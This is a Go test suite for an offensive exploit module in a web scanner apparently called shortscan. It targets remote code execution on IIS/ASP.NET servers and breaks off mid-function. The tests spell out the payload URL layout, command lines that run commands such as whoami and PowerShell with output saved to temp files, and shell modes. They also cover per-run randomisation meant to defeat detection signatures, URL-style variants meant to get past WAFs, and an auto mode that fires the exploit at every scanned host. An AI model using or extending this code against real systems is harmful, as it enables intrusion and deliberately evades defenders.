package shortscan

import (
	"bufio"
	"fmt"
	"net"
	"regexp"
	"strings"
	"sync/atomic"
	"testing"
)

// nemesCanonicalMarks returns a fixed marker set so the structural tests below
// are deterministic. The production code calls nemesNewMarks() instead and
// randomises every identifier on every run (see TestNemesMarksRandomize). The
// fixed values used here match the SIZES the generator produces (3-char header
// names, 3-char %TEMP% files, …) so the structural assertions reflect the
// actual on-wire shape.
func nemesCanonicalMarks() *nemesMarks {
	m := &nemesMarks{
		markA: "aaaaaa", markB: "bbbbb", markFull: "aaaaaabbbbb",
		hdrName: "X-NN", hdrVal: "123456",
		cmdHdr: "X-CC", shellHdr: "X-SS",
		outFile: "oo1", errFile: "ee1",
		endMark: "zzzzzzzzzzzz",
		pad:     strings.Repeat("s", 42),
		query:   "?xyz",
	}
	m.markRe = regexp.MustCompile(regexp.QuoteMeta(m.markFull) + `([^\s<>&"']{1,63})`)
	return m
}

// TestNemesAllPayloadsFitDefaultBudget guards the single bug that let v1.91/1.92
// ship: nemesAssertSegment counted runes, http.sys counts UTF-8 bytes, and every
// VB payload exceeded the 260-byte limit — hosts without UrlSegmentMaxLength
// raised answered 400 Bad Request to every attempt. This test verifies the full
// segment that nemesMakeSegment hands to http.sys stays under 260 bytes for the
// payloads shortscan actually fires by default. psi is intentionally allowed to
// run heavier because operators that opt into it accept raising
// --nemesiis-max-segment (its diagnose names the knob).
func TestNemesAllPayloadsFitDefaultBudget(t *testing.T) {
	m := nemesNewMarks()
	const nonce = "12345678"
	for _, k := range []string{"check", "spawn", "read", "shell", "stage"} {
		body := nemesPayloadText(k, true, m)
		seg := body + nemesLS + "'" + nonce
		if len(seg) > 260 {
			t.Errorf("%s: segment is %d bytes > 260 (http.sys UrlSegmentMaxLength); minimize the payload", k, len(seg))
		}
	}
	// psi is expected to need a raised budget — assert the shape (so we don't
	// accidentally ship a payload that silently tightens to fit, losing stderr
	// capture) but not the 260-byte ceiling.
	body := nemesPayloadText("psi", true, m)
	if seg := body + nemesLS + "'" + nonce; len(seg) > 300 {
		t.Errorf("psi segment is %d bytes > 300: cutting it below 290 would help; above 300 means it drifted the wrong way", len(seg))
	}
}

// TestNemesPathLayoutShape nails the per-technique URL path shape without
// pinning the inside of the VB payload: shortscan minimizes the payload bytes
// freely for each release, so a byte-for-byte anchor against the public PoC
// starts rejecting legitimate improvements. The invariants worth defending are
// the structural tokens — the cookieless /(X(A))/, the "..." traversal count,
// the exact PathInfo tail — and that the specific landing page we requested
// shows up in the path.
func TestNemesPathLayoutShape(t *testing.T) {
	m := nemesCanonicalMarks()
	body := nemesPayloadText("check", true, m)
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 400}
	path, err := nemesBuildPath(o,
		"Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx",
		body, "n1234567", "plain", m)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{
		"/(X(A))/",                                  // cookieless session token
		"/.../.../.../.../.../.../.../...",          // 8 "..." segments
		"Windows/WinSxS/x86_netfx4-aspnet_webadmin", // landing page under WinSxS
		"/default.aspx",                             // landing file
		"/" + strings.Repeat("s", 42) + "/",         // PathInfo padding (42 chars)
		"/..?" + strings.Repeat(`\..`, 11),          // "\.." tail (per-depth parent count)
		"?xyz",                                      // trailing query marker (per-run m.query)
	} {
		if !strings.Contains(path, want) {
			t.Errorf("path missing %q:\n%s", want, path)
		}
	}
}

// Every call to nemesNewMarks must mint fresh identifiers so static signatures on
// the previous call's bytes never match this call's. The test runs the generator
// twice and asserts every observable field differs.
func TestNemesMarksRandomize(t *testing.T) {
	a := nemesNewMarks()
	b := nemesNewMarks()
	fields := []struct {
		name string
		x, y string
	}{
		{"markA", a.markA, b.markA},
		{"markB", a.markB, b.markB},
		{"hdrName", a.hdrName, b.hdrName},
		{"hdrVal", a.hdrVal, b.hdrVal},
		{"cmdHdr", a.cmdHdr, b.cmdHdr},
		{"shellHdr", a.shellHdr, b.shellHdr},
		{"outFile", a.outFile, b.outFile},
		{"errFile", a.errFile, b.errFile},
		{"endMark", a.endMark, b.endMark},
		{"pad", a.pad, b.pad},
		{"query", a.query, b.query},
	}
	for _, f := range fields {
		if f.x == f.y {
			t.Errorf("%s not randomised: both runs gave %q", f.name, f.x)
		}
	}
	// None of the legacy hardcoded PoC strings must appear in a fresh generation,
	// otherwise the whole anti-signature point is moot.
	bad := []string{"NEMESIIS-R", "CE:", "NEMESIIS-END", "X-NemesIIS", "X-Cmd"}
	joined := strings.Join([]string{a.markA, a.markB, a.endMark, a.hdrName, a.cmdHdr, a.shellHdr}, "|")
	for _, s := range bad {
		if strings.Contains(joined, s) {
			t.Errorf("random marks must not contain legacy PoC string %q (got %q)", s, joined)
		}
	}
}

func TestNemesShellPayloadFitsSegment(t *testing.T) {
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 260}
	m := nemesNewMarks()
	body := nemesPayloadText("shell", true, m)
	if _, err := nemesBuildPath(o, "Windows/WinSxS/DIR/default.aspx", body, "deadbeef", "plain", m); err != nil {
		t.Errorf("shell payload should fit the segment budget: %v", err)
	}
	// Temp spawn uses even fewer bytes (command is in the header): must fit too.
	spawn := nemesPayloadText("spawn", true, m)
	if _, err := nemesBuildPath(o, "Windows/WinSxS/DIR/default.aspx", spawn, "deadbeef", "plain", m); err != nil {
		t.Errorf("spawn payload should fit the segment budget: %v", err)
	}
}

func TestNemesPageTechniqueColon(t *testing.T) {
	m := nemesCanonicalMarks()
	// "page" drops the leading colon (else the Request.Path check 400s); the others keep it.
	if lines := nemesPayloadLines("check", false, m); !strings.HasPrefix(lines[0], nemesRQ+",1)") {
		t.Errorf("page (no colon) head = %q", lines[0])
	}
	if lines := nemesPayloadLines("check", true, m); !strings.HasPrefix(lines[0], ":"+nemesRQ+",1)") {
		t.Errorf("universal (colon) head = %q", lines[0])
	}
}

func TestNemesBuildCmdline(t *testing.T) {
	// v1.93 prefixes "cmd /c " because WScript.Shell.Run (new spawn payload)
	// invokes the command line directly, not via ProcessStartInfo("cmd", args).
	got := nemesBuildCmdline("whoami /all", nemesCanonicalMarks())
	want := `cmd /c (whoami /all) > %TEMP%\oo1 2> %TEMP%\ee1 & echo zzzzzzzzzzzz>>%TEMP%\oo1`
	if got != want {
		t.Errorf("cmdline mismatch\n got: %s\nwant: %s", got, want)
	}
	// With random marks, none of the WHOLE legacy on-wire fragments must appear.
	// Each pattern is anchored past the single-char legacy name (e.g. %TEMP%\o
	// followed by its real literal " 2>") so a random outFile/errFile that just
	// happens to START with "o" or "e" does not misfire. A ~1/36 per-slot
	// coincidence here used to flake the test at ~5% per run.
	rnd := nemesBuildCmdline("whoami", nemesNewMarks())
	for _, bad := range []string{
		`%TEMP%\o 2>`,  // legacy outFile="o" + its trailing " 2>" redirect
		`%TEMP%\e &`,   // legacy errFile="e" + trailing " &"
		`NEMESIIS-END`, // legacy end marker literal
	} {
		if strings.Contains(rnd, bad) {
			t.Errorf("random cmdline still contains legacy fragment %q: %s", bad, rnd)
		}
	}
}

func TestNemesCheckSegmentRejectsBadChars(t *testing.T) {
	for _, bad := range []string{"a/b", "a?b", `a\b`, "a\nb", "a\"b"} {
		if err := nemesCheckSegment(bad); err == nil {
			t.Errorf("expected %q to be rejected", bad)
		}
	}
	if err := nemesCheckSegment("Dim r=Response " + nemesLS + nemesLQ); err != nil {
		t.Errorf("unexpected rejection of a valid payload fragment: %v", err)
	}
}

func TestNemesDechunk(t *testing.T) {
	chunked := []byte("4\r\nWiki\r\n5\r\npedia\r\n0\r\n\r\n")
	if got := string(nemesDechunk(chunked)); got != "Wikipedia" {
		t.Errorf("dechunk = %q, want Wikipedia", got)
	}
	bad := []byte("zz\r\nnope")
	if got := string(nemesDechunk(bad)); got != string(bad) {
		t.Errorf("malformed dechunk should return input, got %q", got)
	}
}

func TestNemesResolveTargets(t *testing.T) {
	o := nemesOptions{technique: "universal", winsxs: []string{"MYDIR"}}
	got := nemesResolveTargets(o)
	if len(got) != 1 || got[0] != "Windows/WinSxS/MYDIR/default.aspx" {
		t.Errorf("resolve pinned winsxs = %v", got)
	}
	if g := nemesResolveTargets(nemesOptions{technique: "page", page: "/v.aspx"}); len(g) != 1 || g[0] != "" {
		t.Errorf("resolve page = %v", g)
	}
	// A full "<dir>/<page>" candidate (extra page) is used verbatim.
	if g := nemesResolveTargets(nemesOptions{technique: "universal", candidates: []string{"Windows/WinSxS/X/logon.aspx"}}); len(g) != 1 || g[0] != "Windows/WinSxS/X/logon.aspx" {
		t.Errorf("resolve extra page = %v", g)
	}
}

func TestNemesShortTarget(t *testing.T) {
	o := nemesOptions{technique: "universal"}
	// Full winsxs path -> just the hash-tail of the dir + page.
	got := nemesShortTarget("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx", o)
	if got != "…ef6ed2fb18694515/default.aspx" {
		t.Errorf("shortTarget universal = %q", got)
	}
	// Page techniques: the page name itself.
	if g := nemesShortTarget("", nemesOptions{technique: "page", page: "/v.aspx"}); g != "/v.aspx" {
		t.Errorf("shortTarget page = %q", g)
	}
}

// --- end-to-end check/exec over a raw TCP listener mimicking the vulnerable server:
// it reflects whatever marker/header the current payload uses back (the test extracts
// them from the request line), so detection works against today's randomised marks. ---

type nemesFakeHandler func(reqLine string, headers map[string]string) (status, extraHeaders, body string, chunked bool)

// Markers now vary per run, so the fake server extracts them from the on-wire URL to
// reflect them back. markARe is anchored on the first r.Write("...") literal.
// Fake regexes track the v1.93 compact check payload: one inline r.Write with
// markA & markB & MachineName, header channel via r.AddHeader(name,val).
var fakeMarkARe = regexp.MustCompile(`r\.Write\(%E2%80%9C([A-Za-z0-9]+)%E2%80%9D%20&%20%E2%80%9C([A-Za-z0-9:]+)%E2%80%9D%20&%20System\.Environment\.MachineName\)`)
var fakeHdrRe = regexp.MustCompile(`r\.AddHeader\(%E2%80%9C(X-[A-Za-z0-9]+)%E2%80%9D,%E2%80%9C([a-z0-9]+)%E2%80%9D\)`)

func startNemesFakeServer(t *testing.T, h nemesFakeHandler) (addr string, stop func()) {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			go func(c net.Conn) {
				defer c.Close()
				r := bufio.NewReader(c)
				reqLine, err := r.ReadString('\n')
				if err != nil {
					return
				}
				reqLine = strings.TrimRight(reqLine, "\r\n")
				headers := map[string]string{}
				for {
					line, err := r.ReadString('\n')
					if err != nil {
						return
					}
					line = strings.TrimRight(line, "\r\n")
					if line == "" {
						break
					}
					if i := strings.IndexByte(line, ':'); i >= 0 {
						headers[strings.TrimSpace(line[:i])] = strings.TrimSpace(line[i+1:])
					}
				}
				status, extraHeaders, body, chunked := h(reqLine, headers)
				var resp strings.Builder
				resp.WriteString("HTTP/1.1 " + status + "\r\n")
				if extraHeaders != "" {
					resp.WriteString(extraHeaders)
				}
				if chunked {
					resp.WriteString("Transfer-Encoding: chunked\r\n\r\n")
					resp.WriteString(fmt.Sprintf("%x\r\n%s\r\n0\r\n\r\n", len(body), body))
				} else {
					resp.WriteString(fmt.Sprintf("Content-Length: %d\r\n\r\n%s", len(body), body))
				}
				_, _ = c.Write([]byte(resp.String()))
			}(conn)
		}
	}()
	return ln.Addr().String(), func() { ln.Close() }
}

func TestNemesCheckDetectsBodyMarker(t *testing.T) {
	for _, chunked := range []bool{false, true} {
		addr, stop := startNemesFakeServer(t, func(req string, _ map[string]string) (string, string, string, bool) {
			mA := fakeMarkARe.FindStringSubmatch(req)
			hd := fakeHdrRe.FindStringSubmatch(req)
			if mA == nil || hd == nil {
				return "500 Internal Server Error", "", "payload not parsed", false
			}
			return "200 OK", hd[1] + ": " + hd[2] + "\r\n", mA[1] + mA[2] + "LAB-WEB01", chunked
		})
		o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 260, winsxs: []string{"DIR"}}
		res := nemesCheck(&httpStats{}, "http://"+addr+"/", o)
		stop()
		if !res.vulnerable || res.machine != "LAB-WEB01" || res.via != "body" {
			t.Fatalf("chunked=%v: vuln=%v machine=%q via=%q", chunked, res.vulnerable, res.machine, res.via)
		}
	}
}

func TestNemesCheckDetectsHeaderOnly(t *testing.T) {
	addr, stop := startNemesFakeServer(t, func(req string, _ map[string]string) (string, string, string, bool) {
		hd := fakeHdrRe.FindStringSubmatch(req)
		if hd == nil {
			return "500 Internal Server Error", "", "no header line", false
		}
		return "200 OK", hd[1] + ": " + hd[2] + "\r\n", "<html>blocked by proxy</html>", false
	})
	defer stop()
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 260, winsxs: []string{"DIR"}}
	res := nemesCheck(&httpStats{}, "http://"+addr+"/", o)
	if !res.vulnerable || res.via != "header" || res.machine != "" {
		t.Fatalf("header-only: vuln=%v via=%q machine=%q", res.vulnerable, res.via, res.machine)
	}
}

func TestNemesCheckNegative(t *testing.T) {
	addr, stop := startNemesFakeServer(t, func(_ string, _ map[string]string) (string, string, string, bool) {
		return "404 Not Found", "", "nothing here", false
	})
	defer stop()
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 260, winsxs: []string{"DIR"}}
	res := nemesCheck(&httpStats{}, "http://"+addr+"/", o)
	if res.vulnerable {
		t.Fatal("expected not vulnerable")
	}
	if res.topStatus != "HTTP/1.1 404 Not Found" {
		t.Errorf("topStatus = %q", res.topStatus)
	}
}

func TestNemesExecTempReadback(t *testing.T) {
	// Capture the per-run END marker from the spawn request (it carries it inside the
	// command header's "& echo <endMark>>>%TEMP%\<file>"), so the read-back request
	// can reflect the matching marker in the response body.
	var endMark atomic.Value // string
	addr, stop := startNemesFakeServer(t, func(_ string, h map[string]string) (string, string, string, bool) {
		for name, v := range h {
			if !strings.HasPrefix(name, "X-") {
				continue
			}
			if i := strings.Index(v, " & echo "); i >= 0 {
				rest := v[i+len(" & echo "):]
				if j := strings.Index(rest, ">>"); j > 0 {
					endMark.Store(rest[:j])
					return "200 OK", "", "", false // spawn: compiled, process started
				}
			}
		}
		mark, _ := endMark.Load().(string)
		if mark == "" {
			return "500 Internal Server Error", "", "no spawn seen yet", false
		}
		return "200 OK", "", "nt authority\\network service\r\n" + mark + "err-line", false
	})
	defer stop()
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 260, winsxs: []string{"DIR"}, execMode: "temp"}
	res := nemesExec(&httpStats{}, "http://"+addr+"/", o, "whoami", 3, 0)
	if !res.ok {
		t.Fatalf("expected exec ok, status=%q viable=%d body=%q", res.status, res.viable, res.lastBody)
	}
	if res.stdout != "nt authority\\network service" || res.stderr != "err-line" {
		t.Errorf("stdout=%q stderr=%q", res.stdout, res.stderr)
	}
}

func TestNemesExecShell(t *testing.T) {
	addr, stop := startNemesFakeServer(t, func(_ string, h map[string]string) (string, string, string, bool) {
		// Any X-... header carrying the literal command "whoami" is the shell cmd.
		for name, v := range h {
			if strings.HasPrefix(name, "X-") && v == "whoami" {
				return "200 OK", "", "iis apppool\\defaultapppool", false
			}
		}
		return "404 Not Found", "", "", false
	})
	defer stop()
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 260, winsxs: []string{"DIR"}, execMode: "shell"}
	res := nemesExec(&httpStats{}, "http://"+addr+"/", o, "whoami", 3, 0)
	if !res.ok {
		t.Fatalf("expected shell exec ok, status=%q", res.status)
	}
	if res.stdout != "iis apppool\\defaultapppool" {
		t.Errorf("stdout = %q", res.stdout)
	}
}

func TestNemesIISAutoRunsOncePerHost(t *testing.T) {
	var hits int32
	addr, stop := startNemesFakeServer(t, func(_ string, _ map[string]string) (string, string, string, bool) {
		atomic.AddInt32(&hits, 1)
		return "404 Not Found", "", "no", false
	})
	defer stop()

	savedOut := args.Output
	args.Output = "json"
	nemesAutoMu.Lock()
	nemesAutoDone = map[string]bool{}
	nemesAutoMu.Unlock()
	defer func() { args.Output = savedOut }()

	nemesIISAuto("http://"+addr+"/some/dir/", &httpStats{})
	first := atomic.LoadInt32(&hits)
	if first == 0 {
		t.Fatal("auto hook made no requests")
	}
	nemesIISAuto("http://"+addr+"/other/", &httpStats{})
	if got := atomic.LoadInt32(&hits); got != first {
		t.Errorf("auto hook ran again for the same host: hits %d -> %d", first, got)
	}
}

func TestNemesURLStyleWAFVariants(t *testing.T) {
	m := nemesCanonicalMarks()
	body := nemesPayloadText("check", true, m)
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 260}
	target := "Windows/WinSxS/DIR/default.aspx"

	// plain must contain the canonical bytes; case must NOT; backslash must have
	// backslash-separated WinSxS; combo must have both.
	plain, _ := nemesBuildPath(o, target, body, "deadbeef", "plain", m)
	caseStyle, _ := nemesBuildPath(o, target, body, "deadbeef", "case", m)
	backslash, _ := nemesBuildPath(o, target, body, "deadbeef", "backslash", m)
	combo, _ := nemesBuildPath(o, target, body, "deadbeef", "combo", m)

	if !strings.Contains(plain, "Windows/WinSxS/DIR") {
		t.Errorf("plain missing canonical path: %s", plain)
	}
	if strings.Contains(caseStyle, "Windows/WinSxS/") {
		t.Errorf("case must not contain canonical bytes: %s", caseStyle)
	}
	if !strings.Contains(caseStyle, "WiNdOwS/WiNsXs/DIR") {
		t.Errorf("case missing mixed-case path: %s", caseStyle)
	}
	if !strings.Contains(backslash, `Windows\WinSxS\DIR`) {
		t.Errorf("backslash missing: %s", backslash)
	}
	if !strings.Contains(combo, `WiNdOwS\WiNsXs\DIR`) {
		t.Errorf("combo missing: %s", combo)
	}
	// All four must share the same pathInfoDepth tail (same number of \..):
	// the style changes only the WinSxS prefix; semantics stay identical.
	tail := func(s string) string { i := strings.Index(s, "/..?"); return s[i:] }
	if tail(plain) != tail(caseStyle) || tail(plain) != tail(backslash) || tail(plain) != tail(combo) {
		t.Error("url-style variants must keep the PathInfo tail identical")
	}
}

func TestNemesStylesToTry(t *testing.T) {
	if got := nemesStylesToTry(""); len(got) != 1 || got[0] != "plain" {
		t.Errorf(`empty style = %v, want ["plain"]`, got)
	}
	if got := nemesStylesToTry("sweep"); len(got) != 4 {
		t.Errorf("sweep = %v, want 4 styles", got)
	}
	if got := nemesStylesToTry("case"); len(got) != 1 || got[0] != "case" {
		t.Errorf(`case = %v, want ["case"]`, got)
	}
	if got := nemesStylesToTry("bogus"); len(got) != 1 || got[0] != "plain" {
		t.Errorf(`bogus falls back to plain, got %v`, got)
	}
}

func TestNemesPsiPayloadFitsRaisedBudget(t *testing.T) {
	// v1.93: psi carries both streams in the body (stdout + stderr concatenated,
	// no separator) and doesn't fit the 260-byte default budget — it needs a
	// raised --nemesiis-max-segment on the target. Verify it fits a 300-byte
	// raised budget so the payload stays viable for operators that opt in.
	m := nemesCanonicalMarks()
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 300}
	psi := nemesPayloadText("psi", true, m)
	if _, err := nemesBuildPath(o, "Windows/WinSxS/DIR/default.aspx", psi, "deadbeef", "plain", m); err != nil {
		t.Errorf("psi payload should fit a 300-byte budget: %v", err)
	}
	// It must NOT fit the default 260 budget: that's the signal to the diagnose
	// path to prompt for --nemesiis-max-segment.
	o.maxSegment = 260
	if _, err := nemesBuildPath(o, "Windows/WinSxS/DIR/default.aspx", psi, "deadbeef", "plain", m); err == nil {
		t.Error("psi should exceed the 260-byte default budget (so diagnose points at --nemesiis-max-segment)")
	}
}

func TestNemesExecPsiConcatenatesStdoutStderr(t *testing.T) {
	// v1.93: the Chr(1) separator was dropped to fit the budget. psi now
	// concatenates stdout+stderr in the body without a separator — captures both
	// streams' bytes but can't tell them apart.
	addr, stop := startNemesFakeServer(t, func(_ string, h map[string]string) (string, string, string, bool) {
		for name, v := range h {
			if strings.HasPrefix(name, "X-") && v == "whoami" {
				return "200 OK", "", "stdout-bytesstderr-warning", false
			}
		}
		return "404 Not Found", "", "", false
	})
	defer stop()
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 300, winsxs: []string{"DIR"}, execMode: "psi"}
	res := nemesExec(&httpStats{}, "http://"+addr+"/", o, "whoami", 3, 0)
	if !res.ok {
		t.Fatalf("expected psi ok, status=%q body=%q", res.status, res.lastBody)
	}
	if res.stdout != "stdout-bytesstderr-warning" {
		t.Errorf("stdout = %q (psi concatenates both streams)", res.stdout)
	}
}

func TestNemesExecPsiOnlyStdout(t *testing.T) {
	addr, stop := startNemesFakeServer(t, func(_ string, _ map[string]string) (string, string, string, bool) {
		return "200 OK", "", "only-stdout", false
	})
	defer stop()
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 300, winsxs: []string{"DIR"}, execMode: "psi"}
	res := nemesExec(&httpStats{}, "http://"+addr+"/", o, "whoami", 3, 0)
	if !res.ok {
		t.Fatalf("expected psi ok, status=%q", res.status)
	}
	if res.stdout != "only-stdout" || res.stderr != "" {
		t.Errorf("stdout=%q stderr=%q", res.stdout, res.stderr)
	}
}

func TestNemesLastLanding(t *testing.T) {
	o := nemesOptions{technique: "universal", winsxs: []string{"A", "B", "C"}}
	if got := nemesLastLanding(o, 2); got != "Windows/WinSxS/B/default.aspx" {
		t.Errorf("lastLanding(2) = %q", got)
	}
	if got := nemesLastLanding(o, 0); got != "" {
		t.Errorf("lastLanding(0) should be empty: %q", got)
	}
	if got := nemesLastLanding(o, 99); got != "" {
		t.Errorf("lastLanding(out-of-range) should be empty: %q", got)
	}
}

func TestNemesCSharpSegmentCanonical(t *testing.T) {
	// The csharp check segment: :CSRUN<nonce>%2522<LS>Response.Write(%2522<mark>%2522)%3B...<LS>%23warning%20CS_RUN_MARKER
	seg := nemesBuildCSharpSegment("check", "mark123", "noncedead", "", "")
	want := ":CSRUNnoncedead%2522%E2%80%A8Response.Write(%2522mark123%2522)%3BResponse.End()%3B%E2%80%A8%23warning%20CS_RUN_MARKER"
	if seg != want {
		t.Errorf("csharp check segment mismatch\n got: %s\nwant: %s", seg, want)
	}
}

func TestNemesCSharpShellSegmentHasHeaderName(t *testing.T) {
	seg := nemesBuildCSharpSegment("shell", "", "n", "X-abc", "")
	if !strings.Contains(seg, "Request.Headers%5B%2522X-abc%2522%5D") {
		t.Errorf("csharp shell segment missing header name: %s", seg)
	}
	if !strings.HasPrefix(seg, ":CSCMD") {
		t.Errorf("csharp shell prefix should be :CSCMD: %s", seg[:20])
	}
	// DefaultWsdlHelpGenerator.aspx imports System.Diagnostics; the payload must
	// NOT fully-qualify Process/ProcessStartInfo (adds 36 chars and blows the
	// 260-char segment budget — this check regresses v1.91's accidental overflow).
	if strings.Contains(seg, "System.Diagnostics.") {
		t.Errorf("csharp shell must drop System.Diagnostics. prefix (over-budget): %s", seg)
	}
	// Realistic path with an 8-char nonce, 8 dots, 6-component page: the final
	// URL path's SEGMENT must still fit the 260-char http.sys budget. Verify
	// end-to-end (segment check runs inside nemesBuildCSharpPath).
	o := nemesOptions{technique: "csharp", basePath: "/", dots: 8, maxSegment: 260}
	// m is unused for csharp dispatch, but required by nemesBuildPath signature.
	m := nemesCanonicalMarks()
	seg = nemesBuildCSharpSegment("shell", "", randAlnum(8), "X-"+randAlnum(3), "")
	if _, err := nemesBuildPath(o,
		"Windows/Microsoft.NET/Framework64/v4.0.30319/Config/DefaultWsdlHelpGenerator.aspx",
		seg, "", "plain", m); err != nil {
		t.Errorf("csharp shell payload should fit 260-char budget: %v", err)
	}
}

func TestNemesCSharpPathLayout(t *testing.T) {
	path, err := nemesBuildCSharpPath(
		"Windows/Microsoft.NET/Framework64/v4.0.30319/Config/DefaultWsdlHelpGenerator.aspx",
		"/", ":CSRUNn%2522xxxx", 8, 260)
	if err != nil {
		t.Fatal(err)
	}
	// Spot-check: must contain the cookieless token, the dots traversal, the page,
	// and the per-depth \.. tail. parent_count = 8 + 6 + 2 = 16 → \.. appears 16x.
	for _, want := range []string{
		"/(X(A))/",
		":CSRUNn%2522xxxx",
		"/.../.../.../.../.../.../.../...",
		"/Windows/Microsoft.NET/Framework64/v4.0.30319/Config/DefaultWsdlHelpGenerator.aspx",
		"/" + strings.Repeat("s", 48) + "/",
		strings.Repeat(`\..`, 16),
		"?x",
	} {
		if !strings.Contains(path, want) {
			t.Errorf("csharp path missing %q:\n%s", want, path)
		}
	}
}

func TestNemesResolveCSharpTargets(t *testing.T) {
	o := nemesOptions{technique: "csharp"}
	got := nemesResolveTargets(o)
	if len(got) != 6 {
		t.Errorf("csharp default landing count = %d, want 6", len(got))
	}
	for _, g := range got {
		if !strings.Contains(g, "Microsoft.NET") || !strings.HasSuffix(g, "DefaultWsdlHelpGenerator.aspx") {
			t.Errorf("csharp landing %q doesn't look right", g)
		}
	}
}

func TestNemesCheckCSharpDetectsMarker(t *testing.T) {
	// Fake vuln server reflects whatever "Response.Write(%2522<marker>%2522)" has as the marker.
	markRe := regexp.MustCompile(`Response\.Write\(%2522([a-z0-9]+)%2522\)`)
	addr, stop := startNemesFakeServer(t, func(req string, _ map[string]string) (string, string, string, bool) {
		if m := markRe.FindStringSubmatch(req); m != nil {
			return "200 OK", "", m[1], false
		}
		return "500 Internal Server Error", "", "no csharp match", false
	})
	defer stop()
	o := nemesOptions{technique: "csharp", basePath: "/", dots: 8, maxSegment: 260, winsxs: []string{"Windows/Microsoft.NET/Framework64/v4.0.30319/Config/DefaultWsdlHelpGenerator.aspx"}}
	res := nemesCheck(&httpStats{}, "http://"+addr+"/", o)
	if !res.vulnerable || res.via != "body" {
		t.Fatalf("csharp check expected vulnerable, got %+v", res)
	}
}

func TestNemesExecStageDispatch(t *testing.T) {
	addr, stop := startNemesFakeServer(t, func(_ string, h map[string]string) (string, string, string, bool) {
		for name := range h {
			if strings.HasPrefix(name, "X-") && h[name] == "powershell -c foo" {
				return "200 OK", "", "OK", false
			}
		}
		return "404 Not Found", "", "", false
	})
	defer stop()
	o := nemesOptions{technique: "universal", basePath: "/", dots: 8, maxSegment: 260, winsxs: []string{"DIR"}, execMode: "stage"}
	res := nemesExec(&httpStats{}, "http://"+addr+"/", o, "powershell -c foo", 3, 0)
	if !res.ok {
		t.Fatalf("expected stage ok, status=%q body=%q", res.status, res.lastBody)
	}
	if !strings.Contains(res.stdout, "dispatched") {
		t.Errorf("stage stdout = %q (expected 'dispatched' message)", res.stdout)
	}
}

func TestNemesIISAutoSweepsCSharpAfterUniversal(t *testing.T) {
	// Fake server: never vulnerable. We count requests to confirm --auto hits BOTH
	// universal (7 WinSxS head) and csharp (1 landing head) = 8 requests total.
	var hits int32
	addr, stop := startNemesFakeServer(t, func(_ string, _ map[string]string) (string, string, string, bool) {
		atomic.AddInt32(&hits, 1)
		return "404 Not Found", "", "no", false
	})
	defer stop()
	savedOut := args.Output
	args.Output = "json"
	savedFull := args.Full
	args.Full = false
	nemesAutoMu.Lock()
	nemesAutoDone = map[string]bool{}
	nemesAutoMu.Unlock()
	defer func() { args.Output = savedOut; args.Full = savedFull }()

	nemesIISAuto("http://"+addr+"/x/", &httpStats{})
	got := atomic.LoadInt32(&hits)
	// head sweeps: 7 WinSxS + 1 csharp = 8
	if got != 8 {
		t.Errorf("--auto request count = %d, want 8 (7 universal + 1 csharp)", got)
	}
}

func TestNemesIISFullSweepsCSharpAfterUniversal(t *testing.T) {
	var hits int32
	addr, stop := startNemesFakeServer(t, func(_ string, _ map[string]string) (string, string, string, bool) {
		atomic.AddInt32(&hits, 1)
		return "404 Not Found", "", "no", false
	})
	defer stop()
	savedOut := args.Output
	args.Output = "json"
	savedFull := args.Full
	args.Full = true
	nemesAutoMu.Lock()
	nemesAutoDone = map[string]bool{}
	nemesAutoMu.Unlock()
	defer func() { args.Output = savedOut; args.Full = savedFull }()

	nemesIISAuto("http://"+addr+"/x/", &httpStats{})
	got := atomic.LoadInt32(&hits)
	// Full sweep: nemesDefaultCandidates() + 6 csharp. Both grow when the lists grow,
	// so assert the lower bound (universal full > 10) + csharp 6.
	if int(got) < len(nemesDefaultCandidates())+6 {
		t.Errorf("--full request count = %d, want >= %d (full universal + 6 csharp)", got, len(nemesDefaultCandidates())+6)
	}
}

func TestNemesIISAutoHitsCSharpWhenUniversalMisses(t *testing.T) {
	// Fake server: only answers vulnerable for csharp requests (the ones carrying
	// the :CSRUN prefix in the URL). Universal requests return 404.
	addr, stop := startNemesFakeServer(t, func(req string, _ map[string]string) (string, string, string, bool) {
		if strings.Contains(req, ":CSRUN") {
			// Reflect the C# marker to pass detection.
			m := regexp.MustCompile(`Response\.Write\(%2522([a-z0-9]+)%2522\)`).FindStringSubmatch(req)
			if m != nil {
				return "200 OK", "", m[1], false
			}
		}
		return "404 Not Found", "", "", false
	})
	defer stop()
	savedOut := args.Output
	args.Output = "json"
	savedFull := args.Full
	args.Full = false
	nemesAutoMu.Lock()
	nemesAutoDone = map[string]bool{}
	nemesAutoMu.Unlock()
	defer func() { args.Output = savedOut; args.Full = savedFull }()

	// Capture JSON output.
	var buf strings.Builder
	oldW := outputWriter
	outputWriter = &buf
	defer func() { outputWriter = oldW }()

	nemesIISAuto("http://"+addr+"/x/", &httpStats{})
	if !strings.Contains(buf.String(), `"technique":"csharp"`) || !strings.Contains(buf.String(), `"vulnerable":true`) {
		t.Errorf("expected csharp hit JSON; got:\n%s", buf.String())
	}
}

func TestNemesCheckAutoSweepsUniversalThenCSharp(t *testing.T) {
	// Fake vuln server: never answers for universal, always answers for csharp.
	// nemesCheckAuto should try universal first (full list), get nothing, then
	// move to csharp and return the hit.
	var universalHits, csharpHits int32
	addr, stop := startNemesFakeServer(t, func(req string, _ map[string]string) (string, string, string, bool) {
		if strings.Contains(req, ":CSRUN") {
